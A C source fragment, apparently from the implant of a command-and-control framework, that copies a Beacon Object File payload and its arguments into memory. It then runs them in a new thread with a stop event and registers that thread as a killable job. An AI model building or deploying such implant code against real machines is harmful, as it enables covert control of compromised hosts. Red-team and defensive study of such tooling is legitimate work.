    CoffeeParams->EntryName      = Instance->Win32.LocalAlloc( LPTR, EntryNameSize );
    CoffeeParams->CoffeeData     = Instance->Win32.LocalAlloc( LPTR, CoffeeDataSize );
    CoffeeParams->ArgData        = Instance->Win32.LocalAlloc( LPTR, ArgSize );
    CoffeeParams->EntryNameSize  = EntryNameSize;
    CoffeeParams->CoffeeDataSize = CoffeeDataSize;
    CoffeeParams->ArgSize        = ArgSize;
    CoffeeParams->RequestID      = RequestID;

    MemCopy( CoffeeParams->EntryName,  EntryName,  EntryNameSize  );
    MemCopy( CoffeeParams->CoffeeData, CoffeeData, CoffeeDataSize );
    MemCopy( CoffeeParams->ArgData,    ArgData,    ArgSize        );

    /* Create the stop event async BOFs (BeaconGetStopJobEvent) wait on.
     * JobKill signals it so a long-running BOF can be cancelled. */
    SysNtCreateEvent( &StopEvent, EVENT_ALL_ACCESS, NULL, SynchronizationEvent, FALSE );
    CoffeeParams->StopEvent = StopEvent;

    InjectionCtx.Parameter = CoffeeParams;

    hThread = ThreadCreate( THREAD_METHOD_NTCREATEHREADEX, NtCurrentProcess(), x64, CoffeeRunnerThread, CoffeeParams, &ThreadId );

    if ( ! hThread ) {
        PRINTF( "Failed to create new CoffeeRunnerThread thread: %d", NtGetLastError() )
        PACKAGE_ERROR_WIN32

        if ( StopEvent )
            SysNtClose( StopEvent );

        DATA_FREE( CoffeeParams->ArgData,    ArgSize        );
        DATA_FREE( CoffeeParams->CoffeeData, CoffeeDataSize );
        DATA_FREE( CoffeeParams->EntryName,  EntryNameSize  );
        DATA_FREE( CoffeeParams,             sizeof( COFFEE_PARAMS ) );
    } else {
        Instance->Threads++;

        /* Register the thread as a killable job; Data carries the stop event
         * handle so JobKill can signal it before terminating the thread. */
        JobAdd( RequestID, ThreadId, JOB_TYPE_THREAD, JOB_STATE_RUNNING, hThread, ( PVOID ) StopEvent );
    }
}
